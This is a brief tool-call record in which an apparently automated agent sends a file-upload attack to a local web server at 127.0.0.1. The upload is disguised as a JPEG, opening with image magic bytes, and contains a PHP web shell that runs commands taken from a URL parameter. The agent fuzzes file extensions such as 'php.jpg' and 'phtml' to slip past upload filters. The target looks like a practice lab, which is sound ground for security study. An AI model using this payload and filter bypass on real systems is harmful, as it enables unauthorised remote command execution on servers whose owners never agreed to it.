# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"--BOUND\r\nContent-Disposition: form-data; name=\"userfile\"; filename=\"shell.{{params(ext)}}\"\r\nContent-Type: image/jpeg\r\n\r\nÿØÿà\u003c?php system($_GET['cmd']); ?\u003e\r\n--BOUND--\r\n","concurrent":5,"content-type":"multipart/form-data; boundary=BOUND","fuzztag":true,"max-requests":5,"method":"POST","url":"http://127.0.0.1:32863/index.php","variables":{"ext":["jpg","jpeg","JPG","php.jpg","phtml"]}},"identifier":"upload_jpeg_variants"}
```

